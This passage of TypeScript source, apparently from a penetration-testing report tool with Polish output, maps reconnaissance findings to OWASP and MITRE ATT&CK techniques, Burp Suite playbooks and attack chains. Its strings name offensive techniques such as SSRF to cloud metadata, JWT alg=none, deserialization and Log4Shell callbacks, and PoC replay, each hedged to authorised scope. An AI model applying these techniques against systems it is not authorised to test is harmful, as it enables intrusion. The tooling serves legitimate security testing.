  entry("A07:2021", "Identification and Authentication Failures", [
    ...(sessionCookies.length ? [`cookies sesyjne: ${sessionCookies.slice(0, 4).join("; ")}`] : []),
    ...(f.cookieIssues?.length && !sessionCookies.length ? [`problemy cookies: ${f.cookieIssues.length}`] : []),
    ...(f.pageInfo?.passwordForms ? [`${f.pageInfo.passwordForms} formularzy z hasłem`] : []),
    ...(admin ? [`${admin} paneli logowania`] : []),
    ...(/jwt|oauth|saml|sso/i.test(stack) || (f.cookieIssues || []).some(c => /jwt/i.test(c)) ? ["JWT/OAuth/SAML w stacku"] : []),
  ], "Intercept logowania: czy hasło tylko HTTPS, token CSRF/rotacja, komunikaty bez enumeracji kont, cookie po logowaniu (Secure/HttpOnly/SameSite, rotacja); BApp JWT Editor (alg=none/key confusion), SAML Raider; bez brute-force poza RoE.", "cookie sesyjne bez flag, akceptacja zmodyfikowanego tokenu JWT, enumeracja kont po komunikatach.");
  entry("A08:2021", "Software and Data Integrity Failures", [
    ...(f.sriIssues?.length ? [`${f.sriIssues.length} hostów bez SRI`] : []),
    ...(f.pageInfo?.externalScriptHosts?.length ? [`skrypty zewnętrzne: ${f.pageInfo.externalScriptHosts.length} hostów`] : []),
    ...(f.pageInfo?.sourceMaps?.length ? [`source maps: ${f.pageInfo.sourceMaps.length}`] : []),
    ...(f.htmlSecrets?.length ? [`potencjalne sekrety w HTML: ${f.htmlSecrets.length}`] : []),
    ...(cveN ? ["CVE deserializacji/aktualizacji — sprawdź opisy"] : []),
  ], "przejrzyj zależności CDN bez integrity, source maps i JS (HTTP history → wyszukaj endpointy/klucze), sprawdź czy deserializacja przyjmuje dane użytkownika (Repeater + Collaborator/ysoserial w labie).", "skrypt z CDN bez integrity, klucz/endpoint z source mapy, callback lub wykonanie kodu z testowego serializowanego obiektu.");
  entry("A09:2021", "Security Logging and Monitoring Failures", [
    ...(f.securityTxt?.length ? [] : (f.hostname ? ["brak security.txt"] : [])),
    ...(f.waf ? [`WAF: ${f.waf} — nie zakładaj alertowania bez testu`] : []),
  ], "Ustal kanał zgłoszeń (security.txt) i zapytaj właściciela o monitoring. Sprawdź, czy cel loguje nieudane logowania i czy działa rate limiting (kilka kontrolowanych prób w RoE); sprawdź też, czy komunikaty błędów nie ujawniają stack trace.", "brak security.txt/kanału zgłoszeń, brak blokady po kontrolowanej serii prób, stack trace w odpowiedzi błędu.");
  entry("A10:2021", "Server-Side Request Forgery (SSRF)", [
    ...(endpoints ? [`${endpoints} endpointów/API (sprawdź parametry url/host/next/image/webhook)`] : []),
    ...(f.pageInfo?.metaRefresh ? ["meta refresh/parametr przekierowania"] : []),
  ], "Repeater: parametr URL/host/plik → adres Burp Collaboratora (DNS/HTTP callback); testuj schematy gopher://, file://, http://169.254.169.254/ (tylko w RoE/labie) i ślepe SSRF przez Collaborator Everywhere.", "callback DNS/HTTP w Collaboratorze lub odpowiedź z zasobu wewnętrznego/metadanych.");
  return lines;
}
/** Mapowanie sygnałów z pasywnego rekonesansu na techniki MITRE ATT&CK (Enterprise) z testem weryfikującym i dowodem.
 *  To hipotezy do sprawdzenia w uzgodnionym zakresie — nie dowód kompromitacji; techniki destrukcyjne/DoS pominięte celowo. */
function attackTechniques(f: Facts): string[] {
  const has = (re: RegExp) => re.test(`${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""}`);
  const cveText = (f.cveDetails || []).map(c => `${c.title || ""} ${c.description || ""}`).join(" ").toLowerCase();
  const critPorts = (f.portDetails || []).filter(p => ["critical", "high"].includes(portInfo(p.port).risk));
  const entries: Array<{ id: string; name: string; signal: string; test: string; evidence: string }> = [];
  const push = (cond: boolean, id: string, name: string, signal: string, test: string, evidence: string) => { if (cond) entries.push({ id, name, signal, test, evidence }); };
  push(!!(f.cveDetails?.length || f.cves?.length || f.cpeCveCount), "T1595.002", "Active Scanning: Vulnerability Scanning",
    `${f.cves?.length || f.cveDetails?.length || f.cpeCveCount} CVE/CPE w danych pasywnych`,
    "nmap -sV (wersja) + nuclei -id <CVE> -u <URL> + msfconsole check; bez skanów destrukcyjnych i bez wysokiego tempa.",
    "banner/wersja + wynik check/Nuclei skorelowany z CVE z sekcji Podatności.");
  push(!!((f.cveDetails || []).some(c => c.kev || (f.exploitPoCs?.[c.id.toUpperCase()]?.length || 0) > 0) || cveText.match(/remote code|command injection|sql injection|deserial|file upload/)), "T1190", "Exploit Public-Facing Application",
    "CVE z PoC/KEV albo klasy RCE/SQLi/upload w opisach podatności",
    "najpierw kopia/lab; na celu pojedyncze żądanie 1:1 z payloadem z PoC w Burp Repeaterze (albo moduł MSF z check).",
    "żądanie i odpowiedź z Repeatera + czas + dowód wersji; przy KEV także wynik check modułu.");
  push(!!(critPorts.length || f.riskyServices?.length), "T1133", "External Remote Services",
    `eksponowane usługi zdalne/ryzykowne: ${(critPorts.length ? critPorts : []).slice(0, 6).map(p => `${p.port}/${p.service || portInfo(p.port).service}`).join(", ") || (f.riskyServices || []).slice(0, 6).join(", ")}`,
    "banner/wersja (nmap -sV), sprawdź czy usługa wymaga MFA/allowlisty; test logowania wyłącznie kontami testowymi w RoE (bez brute-force).",
    "banner usługi + zrzut ekranu/strona logowania z potwierdzeniem MFA lub jej braku.");
  push(!!(f.openAdminPanels?.length || f.pageInfo?.passwordForms), "T1078", "Valid Accounts",
    `${f.openAdminPanels?.length ? `${f.openAdminPanels.length} publicznych paneli admin` : ""}${f.openAdminPanels?.length && f.pageInfo?.passwordForms ? " · " : ""}${f.pageInfo?.passwordForms ? `${f.pageInfo.passwordForms} formularzy z hasłem` : ""}`,
    "Intercept logowania w Burpie: komunikaty błędów (enumeracja kont), MFA, polityka haseł, lockout; domyślne dane testuj tylko na kontach testowych w RoE.",
    "żądanie logowania + cookies przed/po + potwierdzenie MFA/allowlisty (lub jej brak).");
  push(!!(f.pageInfo?.passwordForms || f.openAdminPanels?.length), "T1110", "Brute Force — weryfikacja odporności",
    "formularze logowania/panel bez widocznego rate limitingu (hipoteza)",
    "kontrolowana, mała seria prób (np. 3–5) w RoE, aby sprawdzić lockout/rate limit; bez słowników i credential stuffingu.",
    "statusy odpowiedzi po serii prób + dowód blokady albo jej braku (bez ujawniania haseł).");
  push(!!(f.htmlSecrets?.length || f.pageInfo?.sourceMaps?.length), "T1552.001", "Unsecured Credentials: Credentials In Files",
    `${f.htmlSecrets?.length || 0} potencjalnych sekretów w HTML${f.pageInfo?.sourceMaps?.length ? ` · ${f.pageInfo.sourceMaps.length} source maps` : ""}`,
    "pobierz JS/source mapy przez Burp HTTP history, przeszukaj gitleaks/grep (token, apiKey, secret, password); nie używaj cudzych kluczy do testów.",
    "zredagowany ślad sekretu + plan rotacji; prawdziwe klucze rotuj natychmiast.");
  push(!!(f.cookieIssues?.length || f.corsIssues?.length), "T1539", "Steal Web Session Cookie",
    `${f.cookieIssues?.length ? `problemy cookies: ${f.cookieIssues.length}` : ""}${f.cookieIssues?.length && f.corsIssues?.length ? " · " : ""}${f.corsIssues?.length ? `CORS: ${f.corsIssues.length}` : ""}`,
    "Repeater: obcy Origin + Access-Control-Allow-Credentials; sprawdź Secure/HttpOnly/SameSite, rotację i cookies z Domain dla domeny nadrzędnej.",
    "nagłówki ACAO/ACAC i Set-Cookie (brak flag / odbite Origin); porównanie cookies przed i po logowaniu.");
  push(!!((f.cookieIssues || []).some(c => /jwt/i.test(c)) || has(/jwt|oauth|openid|saml|sso|keycloak|auth0/)), "T1550.001", "Use Alternate Authentication Material: Application Access Token",
    "JWT/OAuth/SAML w stacku lub cookies",
    "BApp JWT Editor (alg=none, key confusion, kid), SAML Raider; porównaj tokeny dwóch kont testowych, sprawdź scope i rotację.",
    "zmodyfikowany token zaakceptowany przez API albo dowód odrzucenia; porównanie claims kont A/B.");
  push(!!(cveText.match(/remote code|command injection|rce|shell|deserial|file upload|path traversal|jndi|log4shell/)), "T1059", "Command and Scripting Interpreter",
    "klasa błędu w opisach CVE wskazuje wykonanie kodu/polecenia",
    "Repeater 1:1 z payloadem z PoC; weryfikuj wynik w odpowiedzi/czasie bez destrukcyjnych komend (użyj neutralnego znacznika, np. echo <unikalny_marker>).",
    "odpowiedź zawierająca wynik kontrolowanego znacznika + żądanie z Burpa; pełne PoC tylko na kopii.");
  push(!!(cveText.match(/file upload|unrestricted upload|webshell|web shell/)), "T1505.003", "Server Software Component: Web Shell",
    "CVE typu unrestricted upload / web shell w dopasowaniach",
    "najpierw lab/staging; na celu wyślij kontrolny plik tylko w RoE i sprawdź, czy jest wykonywany (nie zostawiaj pliku, usuń po teście).",
    "żądanie multipart + odpowiedź serwera; dowód wykonania/odrzucenia + potwierdzenie usunięcia pliku.");
  push(spfPolicyPermissive(f.spfPolicy) || dmarcPolicyWeak(f), "T1566", "Phishing — ocena podszycia domeny",
    `SPF ${f.spfPolicy || "brak"} · DMARC ${f.dmarcPolicy || "brak"}${f.dmarcTestMode ? " (t=y)" : ""}`,
    "zweryfikuj rekordy (dig TXT/MX/DKIM), oceń ryzyko spoofingu; NIE wysyłaj podszytych wiadomości poza zakresem RoE — dowód to rekordy DNS.",
    "zrzut rekordów SPF/DKIM/DMARC i ocena wpływu na procesy biznesowe.");
  push(!!((f.takeoverDetails || []).some(d => d.state === "confirmed" || d.state === "dangling") || f.zoneTransfer?.length), "T1584.001", "Compromise Infrastructure: Domains",
    `${(f.takeoverDetails || []).filter(d => d.state === "confirmed" || d.state === "dangling").length} sygnałów takeover${f.zoneTransfer?.length ? ` · AXFR ${f.zoneTransfer.length} rekordów` : ""}`,
    "dig +short CNAME <host> / dig AXFR; sprawdź, czy usługa hostingowa zwalnia nazwę; rejestruj zasób tylko w RoE — w przeciwnym razie zgłoś właścicielowi.",
    "rekord CNAME/NS + odpowiedź usługi hostingowej albo pełny wynik AXFR.");
  push(!!(f.mixedContent?.length || (f.securityHeadersMissing || []).some(h => /strict-transport/i.test(h)) || f.tlsLatest?.notAfter), "T1557", "Adversary-in-the-Middle",
    `${f.mixedContent?.length ? `mixed content: ${f.mixedContent.length}` : ""}${f.mixedContent?.length && (f.securityHeadersMissing || []).some(h => /strict-transport/i.test(h)) ? " · " : ""}${(f.securityHeadersMissing || []).some(h => /strict-transport/i.test(h)) ? "brak HSTS" : ""}`,
    "testssl.sh --full / sslscan / openssl s_client: protokoły, szyfry, HSTS, łańcuch certyfikatu; w Burpie sprawdź Set-Cookie Secure.",
    "raport testssl/sslscan (protokoły/szyfry/HSTS) + daty i SAN certyfikatu.");
  push(!!(f.openPorts?.length || f.portDetails?.length), "T1046", "Network Service Discovery",
    `${f.openPorts?.length || f.portDetails?.length || 0} otwartych portów w danych pasywnych`,
    "potwierdź własnym nmap -sV -Pn na wskazanych portach (najpierw pasywnie: banner, bez agresywnych skryptów).",
    "wynik nmap -sV: numer portu, usługa, wersja, data/godzina.");
  push(!!(f.robotsDisallow?.length || f.sitemaps?.length || has(/wordpress|drupal|joomla/) || f.wpChecks?.length), "T1087", "Account Discovery",
    `${f.robotsDisallow?.length ? `robots.txt: ${f.robotsDisallow.length} wpisów` : ""}${f.robotsDisallow?.length && (f.wpChecks?.length || has(/wordpress/)) ? " · " : ""}${f.wpChecks?.length || has(/wordpress/) ? "WordPress (REST users / ?author=1)" : ""}`,
    "WordPress: /wp-json/wp/v2/users, ?author=1, /xmlrpc.php (enumeracja); w RoE sprawdź konta techniczne — bez zgadywania haseł.",
    "lista ujawnionych loginów/uzytkowników + żądanie z Burpa (status i treść).");
  push(!!((f.portDetails || []).some(p => ["Bazy danych / cache", "Pliki / udostępnianie", "DevOps / orkiestracja"].includes(portInfo(p.port).category) && ["critical", "high"].includes(portInfo(p.port).risk))), "T1213", "Data from Information Repositories",
    "publiczne bazy/cache/API DevOps bez widocznego uwierzytelnienia (do potwierdzenia)",
    "wyłącznie test odczytem, czy usługa wymaga uwierzytelnienia (np. GET /, PING); przy braku uwierzytelnienia NIE pobieraj danych — zgłoś od razu i zapisz dowód.",
    "banner/wersja + odpowiedź bez logowania (status i nagłówki), bez eksportu danych.");
  push(!!(f.otxMalwareCount || f.otxPulses), "T1071", "Application Layer Protocol (kontekst C2 z OTX)",
    `${f.otxMalwareCount || 0} próbek malware / ${f.otxPulses || 0} pulsów OTX`,
    "skoreluj IOC z pulsów (domeny/IP) z logami DNS/proxy/EDR celu; to hipoteza kampanii, nie dowód infekcji hosta.",
    "dopasowanie IOC w logach albo brak dopasowania + zakres sprawdzonych logów.");
  if (!entries.length) return ["Brak sygnałów zmapowanych na techniki ATT&CK w tej sesji — minimalny zestaw do weryfikacji: T1595.002 (nmap -sV/nuclei po potwierdzeniu wersji), T1190 (test 1:1 tylko z PoC), T1046 (potwierdzenie portów), T1552.001 (sekrety w JS/source mapach)."];
  return entries.map(e => `• ${e.id} ${e.name} — sygnał: ${e.signal}\n   Test: ${e.test}\n   Dowód: ${e.evidence}`);
}
/** Playbook Burp Suite dopasowany do wykrytego stacku — BApps, zakładki i techniki pod konkretne technologie. */
function burpStackPlaybook(f: Facts): string[] {
  const stack = `${(f.technologies || []).map(t => `${t.name} ${t.version || ""}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""}`.toLowerCase();
  const tips: string[] = [];
  if (/wordpress|woocommerce/.test(stack) || f.wpChecks?.length) tips.push("WordPress/WooCommerce: WPScan + Burp — sprawdź /wp-json/wp/v2/users (enumeracja), /xmlrpc.php (pingback/brute-force tylko na kopii), ?author=1 (enumeracja), REST API i nonce; Repeater na parametrach wtyczek, Intruder z wersjami z katalogu WP.");
  if (/drupal|joomla|magento|shopify|prestashop/.test(stack)) tips.push("CMS (Drupal/Joomla/Magento): sprawdź wersję w /CHANGELOG.txt, /administrator/, /user/login, /admin; BApp Param Miner do ukrytych parametrów i nagłówków; CVE per komponent przez Exploit-DB/WPScan (Drupal: droopescan).");
  if (/java|spring|tomcat|struts|log4j|weblogic|jboss/.test(stack)) tips.push("Java/Spring/Tomcat: BApp Collaborator Everywhere (JNDI/LDAP), Java Deserialization Scanner, Hackvertor; payloady Log4Shell/Struts/deserializacji w Repeaterze 1:1, callback przez Collaborator; sprawdź /actuator, /jolokia, /invoker.");
  if (/asp\.?net|iis|\.net|dotnet/.test(stack)) tips.push("ASP.NET/IIS: sprawdź __VIEWSTATE (ViewState bez MAC = RCE), machineKey w web.config, elmah.axd/trace.axd; BApp ViewState/JSON converter; testy deserializacji tylko na kopii.");
  if (/php|laravel|symfony|codeigniter/.test(stack)) tips.push("PHP/Laravel/Symfony: Repeater — LFI/PHP filter chains, debug mode (.env, /_ignition/execute-solution), SSTI (Twig/Blade); BApp Backslash Powered Scanner do fuzzingu składniowego; sprawdź X-Powered-By i błędy stack trace.");
  if (/node|express|next\.?js|nuxt/.test(stack)) tips.push("Node/Express/Next: BApp Param Miner + JSON/XML converter; testuj prototype pollution, NoSQL injection (JSON body), SSRF w parametrach URL; sprawdź /api, /_next/data i source maps.");
  if (/graphql/.test(stack) || (f.pageInfo?.endpoints || []).some(e => /graphql/i.test(e))) tips.push("GraphQL: BApp InQL — introspect schema, find mutations/subscriptions; Repeater — sprawdź autoryzację per field, batching i depth limit; IDOR/BOLA przez zmienne mutation.");
  if (/jwt|oauth|openid|saml|sso/.test(stack) || (f.cookieIssues || []).some(c => /jwt/i.test(c))) tips.push("JWT/OAuth/SAML: BApp JWT Editor (alg=none, key confusion, kid path traversal) i SAML Raider (signature stripping, XXE); porównaj tokeny dwóch kont testowych, sprawdź rotację i scope.");
  if ((f.pageInfo?.endpoints || []).length || (f.httpMethods || []).some(m => ["PUT", "DELETE", "PATCH"].includes(m))) tips.push("API/REST: BApp Autorize — automatyczna kontrola autoryzacji między kontami; Param Miner — ukryte parametry/nagłówki; Content Type Converter — JSON↔XML; Repeater na każdym endpoincie z JS (IDOR/BOLA).");
  if (/cloudflare|akamai|fastly|imperva|f5|waf/.test(`${stack} ${f.waf || ""} ${f.edgeProvider || ""}`.toLowerCase())) tips.push("WAF/CDN: szukaj originu (historyczne DNS/CT, subdomeny bez proxy), testuj Host header i HTTP/2 smuggling; BApp Turbo Intruder do precyzyjnych, wolnych prób; nie próbuj obejść WAF poza zakresem.");
  if (/nginx|apache|httpd|litespeed|caddy/.test(stack)) tips.push("Serwer WWW: Repeater — path traversal/alias (np. /static/../), ujawnienie .git/.env/backupów, nieprawidłowe przepisywanie URL; porównaj zachowanie z nagłówkiem Host i bez niego.");
  if (/react|angular|vue|svelte/.test(stack) || (f.pageInfo?.sourceMaps || []).length) tips.push("Frontend SPA: pobierz JS/source maps z HTTP history, wyszukaj endpointy, klucze i flagi; BApp Param Miner + DOM Invader (wbudowany w Burp) do DOM XSS; testuj API z SPA, nie tylko HTML.");
  if (!tips.length) tips.push("Ogólny start: Target → Scope → Add cel; Proxy → HTTP history (Site map), Repeater 1:1 dla każdego parametru, BApp Autorize (IDOR/BOLA), Param Miner (ukryte parametry), Collaborator Everywhere (SSRF/XXE/blind), Turbo Intruder tylko po potwierdzeniu podatnego parametru.");
  tips.push("BApp obowiązkowe w każdej sesji: Autorize (autoryzacja), Param Miner (ukryte parametry/nagłówki), Collaborator Everywhere (OOB), Turbo Intruder (kontrolowane serie), JSON/XML converter; DOM Invader wbudowany w Burpa do DOM XSS.");
  return tips;
}
/** Precyzyjna etykieta odnośnika referencji CVE: owner/repo/plik, Exploit-DB #id, moduł Rapid7 albo host. */
function exploitRefLabel(r: string): string {
  try {
    const u = new URL(r);
    if (u.hostname.includes("github.com")) { const segs = u.pathname.split("/").filter(Boolean); return segs.length >= 5 ? `${segs[0]}/${segs[1]}/${segs[segs.length - 1]}` : u.pathname.replace(/^\//, ""); }
    if (u.hostname.includes("exploit-db")) return `Exploit-DB #${u.pathname.split("/").pop()}`;
    if (u.hostname.includes("packetstorm")) return `Packet Storm ${u.pathname.split("/")[2] || ""}`.trim();
    if (u.hostname.includes("rapid7")) return u.pathname.replace("/db/modules/", "");
    return u.hostname;
  } catch { return r; }
}
/** Komentarz Burp Suite dopasowany do typu zweryfikowanego exploita: co dokładnie zrobić w Burpie z tym PoC/modułem. */
function burpTipFor(l: ExploitLink, cveContext = ""): string {
  const t = `${l.label} ${l.note || ""} ${cveContext}`.toLowerCase();
  if (l.source.startsWith("Metasploit")) return "Burp: ruch z msfconsole przepuść przez proxy Burpa (opcje proxy w module), aby podejrzeć dokładne żądania modułu w HTTP history";
  if (/sql/.test(t)) return "Burp: Intruder (Sniper) — payload SQLi z PoC w podatny parametr, porównaj czasy/treści odpowiedzi";
  if (/xss|cross-site|reflected/.test(t)) return "Burp: Repeater — sprawdź odbicie payloadu w odpowiedzi; Intruder do fuzzingu kontekstu ujawnionego w PoC";
  if (/ssrf|server-side request|request forgery/.test(t)) return "Burp: Repeater + Collaborator — jako wartość wywołującą URL podstaw adres z Collaboratora";
  if (/upload|file inclusion|lfi|rfi|path traversal|directory traversal/.test(t)) return "Burp: Repeater/Intruder — ścieżka lub multipart z PoC jako parametr/plik, obserwuj odpowiedź serwera";
  if (/xxe|xml external/.test(t)) return "Burp: Repeater — payload XML z PoC 1:1; przy blind XXE podstaw adres DTD z Collaboratora";
  if (/ssti|template injection|twig|jinja|freemarker|velocity/.test(t)) return "Burp: Repeater/Intruder — marker SSTI z PoC w parametr, szukaj obliczonej wartości w odpowiedzi";
  if (/default credential|hardcoded|weak password|default password/.test(t)) return "Burp: Repeater — ręczne sprawdzenie domyślnych danych tylko na kontach testowych, bez brute-force, w uzgodnionym zakresie";
  if (/auth|bypass|login|credential|token/.test(t)) return "Burp: Intercept/Repeater — podmieniaj cookies/tokeny między kontami testowymi i testuj wymuszenie uwierzytelnienia";
  if (/rce|remote code|command|deserial|jndi|log4shell|code execution/.test(t)) return "Burp: Repeater — nagłówek/parametr/body dokładnie jak w PoC (1:1), obserwuj odpowiedź i czasy";
  if (/information disclosure|info disclosure|exposed|leak/.test(t)) return "Burp: pasywnie — obejrzyj odpowiedź z ujawnionymi danymi w HTTP history, bez aktywnych payloadów";
  if (l.source.startsWith("Nuclei")) return "Burp: szablon Nuclei to gotowy zestaw żądań detekcyjnych — uruchom go przez proxy Burpa (--proxy) albo odtwórz żądanie z YAML-a 1:1 w Repeaterze i porównaj odpowiedź z matcherami";
  if (/open redirect|url redirect/.test(t)) return "Burp: Repeater — podstaw parametr url/next/return z PoC na obcy host i sprawdź nagłówek Location";
  if (/csrf|cross-site request forgery/.test(t)) return "Burp: Repeater — usuń/podmień token CSRF i nagłówki Origin/Referer, sprawdź czy żądanie zmieniające stan nadal przechodzi";
  if (/idor|bola|insecure direct object/.test(t)) return "Burp: BApp Autorize + Repeater — wymień ID/rolę na obiekt innego konta testowego i porównaj odpowiedzi";
  if (/request smuggling|cache poisoning|web cache/.test(t)) return "Burp: Repeater/Turbo Intruder — precyzyjne warianty CL/TE lub nagłówków niecache'owanych; porównaj odpowiedzi i zachowanie cache";
  if (/ldap|xpath|nosql/.test(t)) return "Burp: Repeater/Intruder — payload z PoC w parametr/JSON body, obserwuj błędy i różnice odpowiedzi";
  if (/packet storm/.test(t)) return "Burp: skopiuj żądanie z pliku Packet Storm i odtwórz 1:1 w Repeaterze; Intruder tylko na parametrze wskazanym w PoC";
  if (l.source.startsWith("OSV EXPLOIT")) return "Burp: otwórz referencję EXPLOIT z OSV i odwzoruj jej żądanie 1:1 w Repeaterze (payload dokładnie jak w źródle)";
  if (l.source.startsWith("Exploit-DB")) return "Burp: skopiuj body/parametry z wpisu Exploit-DB do Repeatera; Intruder tylko na parametrze wskazanym w PoC";
  if (l.source.startsWith("GitHub PoC")) return "Burp: pobierz payload z repozytorium i wklej go do Repeatera/Intrudera w miejsce wskazane w README PoC";
  if (l.source.startsWith("PoC-in-GitHub") || l.source.startsWith("trickest/cve")) return "Burp: otwórz repozytorium PoC (README/plik exploita wskazuje payload), odtwórz żądanie 1:1 w Repeaterze; Intruder tylko na parametrze wskazanym w PoC";
  if (l.source.startsWith("Sploitus")) return "Burp: otwórz wpis Sploitus, przejdź do źródła (repo/plik), skopiuj payload i odtwórz 1:1 w Repeaterze; Intruder tylko na parametrze z PoC";
  return "Burp: odwzoruj żądanie z PoC 1:1 w Repeaterze, potem ewentualnie Intruder na parametrze z PoC";
}
/** Łańcuchy ataku / scenariusze wynikające z korelacji faktów (co z czym łączyć, krok po kroku, z narzędziami i dowodem). */
function attackChains(f: Facts): string[] {
  const chains: string[] = [];
  const host = f.hostname || f.ip || "<cel>";
  const base = f.baseDomain || f.hostname || "<domena>";
  const confirmed = (f.takeoverDetails || []).filter(d => d.state === "confirmed");
  const dangling = (f.takeoverDetails || []).filter(d => d.state === "dangling");
  if (confirmed.length || dangling.length) {
    const hosts = [...confirmed, ...dangling].map(d => d.host).slice(0, 5);
    chains.push(`1. [Subdomain takeover → phishing/zaufana domena] Warunek: ${confirmed.length ? "potwierdzony" : "dangling CNAME"} (${hosts.join(", ")}). Kroki: 1) sprawdź, czy usługa nadal zwalnia nazwę (dig +short CNAME <host>, HTTP odpowiedź usługi), 2) w RoE zarejestruj zasób kontrolnie albo zgłoś właścicielowi, 3) oceń wpływ na cookies domeny nadrzędnej (Domain=.<base>) i CORS. Narzędzia: dig, curl, Burp (Host: <host> → Repeater). Dowód: zrzut odpowiedzi wskazujący przejętą treść + rekord CNAME.`);
  }
  if (f.zoneTransfer?.length) {
    chains.push(`2. [AXFR → mapa wewnętrznej infrastruktury → dalszy rekonesans] Warunek: otwarty transfer strefy (${f.zoneTransfer.length} rekordów). Kroki: 1) zapisz pełny wynik dig AXFR, 2) wyciągnij hosty dev/staging/vpn/mail/SRV, 3) rozszerz zakres testów o ujawnione nazwy (tylko w RoE), 4) sprawdź, czy nie ma dangling CNAME wśród nich. Narzędzia: dig, dnsx/httpx, Burp (Scope + Host). Dowód: wynik AXFR + lista ujawnionych rekordów.`);
  }
  const pocCves = (f.cveDetails || []).filter(c => c.kev || (f.exploitPoCs?.[c.id.toUpperCase()]?.length || 0) > 0).slice(0, 3);
  if (pocCves.length) {
    chains.push(`3. [CVE z PoC → potwierdzenie wersji → kontrolowany test] Warunek: ${pocCves.map(c => `${c.id}${c.kev ? " (KEV)" : ""}${(f.exploitPoCs?.[c.id.toUpperCase()]?.length || 0) ? " + PoC" : ""}`).join(", ")}. Kroki: 1) potwierdź wersję drugim źródłem (nmap -sV/whatweb/plik), 2) dopasuj przedział podatnych wersji z PoC, 3) najpierw check/nieinwazyjny test w labie, 4) na celu pojedyncze żądanie 1:1 w Burp Repeater (payload z PoC), 5) zapisz żądanie/odpowiedź i czas. Narzędzia: searchsploit, msfconsole (check), nuclei (jeśli szablon jest), Burp Repeater. Dowód: banner wersji + odpowiedź aplikacji na payload/check.`);
  }
  const critPorts = (f.portDetails || []).filter(p => ["critical", "high"].includes(portInfo(p.port).risk));
  if (critPorts.length) {
    chains.push(`4. [Ekspozycja usług krytycznych/wysokich → dostęp bez uwierzytelnienia → eskalacja] Warunek: ${critPorts.slice(0, 6).map(p => `${p.port}/${p.service || portInfo(p.port).service}`).join(", ")}. Kroki: 1) banner/wersja (nmap -sV), 2) test wyłącznie odczytem, czy usługa wymaga uwierzytelnienia (np. GET /, PING, SELECT VERSION() własnym kontem testowym), 3) brak uwierzytelnienia = krytyczna ekspozycja (nie pobieraj danych, zgłoś od razu), 4) jeśli usługa web — przenieś do Burp Repeatera. Narzędzia: nmap, curl, klient usługi, Burp. Dowód: banner + odpowiedź usługi bez logowania.`);
  }
  if (f.openAdminPanels?.length) {
    chains.push(`5. [Publiczny panel administracyjny → słaba ochrona logowania → ryzyko przejęcia konta] Warunek: ${f.openAdminPanels.slice(0, 6).join(", ")}. Kroki: 1) Intercept logowania w Burpie, 2) sprawdź politykę haseł/MFA/lockout i komunikaty błędów (enumeracja kont), 3) testuj tylko konta testowe w RoE (bez brute-force), 4) sprawdź cookies sesyjne (Secure/HttpOnly/SameSite) i rotację po logowaniu. Narzędzia: Burp Proxy/Intercept/Repeater, opcjonalnie Intruder z małą listą. Dowód: żądanie logowania + cookie przed/po + potwierdzenie MFA/allowlisty.`);
  }
  if (f.htmlSecrets?.length || f.pageInfo?.sourceMaps?.length || f.pageInfo?.endpoints?.length) {
    chains.push(`6. [Sekrety/source mapy/endpointy z JS → dostęp do API] Warunek: ${[f.htmlSecrets?.length ? `${f.htmlSecrets.length} potencjalnych sekretów` : "", f.pageInfo?.sourceMaps?.length ? `${f.pageInfo.sourceMaps.length} source maps` : "", f.pageInfo?.endpoints?.length ? `${f.pageInfo.endpoints.length} endpointów` : ""].filter(Boolean).join(" · ")}. Kroki: 1) pobierz JS/source mapy z HTTP history, 2) przeszukaj źródła (gitleaks, grep token/secret/apiKey), 3) skoreluj endpointy z API i sprawdź autoryzację/IDOR dwoma kontami testowymi (Autorize), 4) prawdziwy klucz rotuj natychmiast. Narzędzia: Burp Site map/HTTP history, gitleaks, Autorize, Repeater. Dowód: endpoint/sekret z mapy (zredagowany) + odpowiedź API.`);
  }
  if (f.corsIssues?.length || f.cookieIssues?.length) {
    chains.push(`7. [CORS + cookies sesyjne → kradzież sesji/danych ofiary] Warunek: ${[f.corsIssues?.length ? `CORS: ${f.corsIssues.length}` : "", f.cookieIssues?.length ? `cookies: ${f.cookieIssues.length}` : ""].filter(Boolean).join(" · ")}. Kroki: 1) Repeater: zmień Origin na obcy host, sprawdź ACAO/ACAC, 2) sprawdź flagi Secure/HttpOnly/SameSite i rotację sesji, 3) oceń, jakie dane zwraca API z credentials, 4) testuj wyłącznie na kontach testowych. Narzędzia: Burp Repeater, przeglądarka z DevTools. Dowód: nagłówki ACAO/ACAC + Set-Cookie.`);
  }
  if (dmarcPolicyWeak(f) || spfPolicyPermissive(f.spfPolicy)) {
    chains.push(`8. [Słaba ochrona e-mail → spoofing domeny] Warunek: ${[f.dmarcPolicy ? `DMARC ${f.dmarcPolicy}${f.dmarcTestMode ? " (t=y)" : ""}` : "", spfPolicyPermissive(f.spfPolicy) ? `SPF ${f.spfPolicy}` : ""].filter(Boolean).join(" · ")}. Kroki: 1) zweryfikuj rekordy DKIM/SPF/DMARC (dig), 2) oceń wpływ na procesy biznesowe (phishing z domeny), 3) zgłoś jako osobne ryzyko; nie wysyłaj podszytych wiadomości poza zakresem. Narzędzia: dig, mail-tester/Swaks (odczyt). Dowód: rekordy DNS + polityka DMARC.`);
  }
  const eol = (f.eolStatus || []).filter(e => !e.supported);
  if (eol.length) {
    chains.push(`9. [Wersja po EOL → brak poprawek → trwała ekspozycja] Warunek: ${eol.slice(0, 6).map(e => `${e.name} ${e.version}`).join(", ")}. Kroki: 1) potwierdź wersję, 2) sprawdź znane CVE/PoC (sekcja Podatności), 3) ogranicz ekspozycję do czasu migracji (VPN/allowlist/WAF), 4) zaplanuj aktualizację. Narzędzia: nmap -sV, Exploit-DB/NVD, Burp. Dowód: banner wersji + wynik wyszukiwania CVE.`);
  }
  if (!chains.length) chains.push("Brak wystarczających sygnałów do zbudowania łańcucha ataku w tej sesji — wykonaj baseline (fingerprint, porty, nagłówki, TLS), a po potwierdzeniu wersji wróć do sekcji „Podatności i exploity”.");
  return chains;
}
/** Konkretny plan testów per wykryta technologia (co sprawdzić, jakim narzędziem, gdzie w Burpie i jaki dowód zebrać). */
function techPentestChecklist(f: Facts): string[] {
  const techs = uniq((f.technologies || []).map(t => `${t.name}\u0000${t.version || ""}`))
    .map(key => { const [name, version] = key.split("\u0000"); return { name, version }; });
  const stack = `${techs.map(t => `${t.name} ${t.version}`).join(" ")} ${f.serverHeader || ""} ${f.poweredBy || ""} ${f.httpTitle || ""}`.toLowerCase();
  const lines: string[] = [];
  for (const t of techs.slice(0, 10)) {
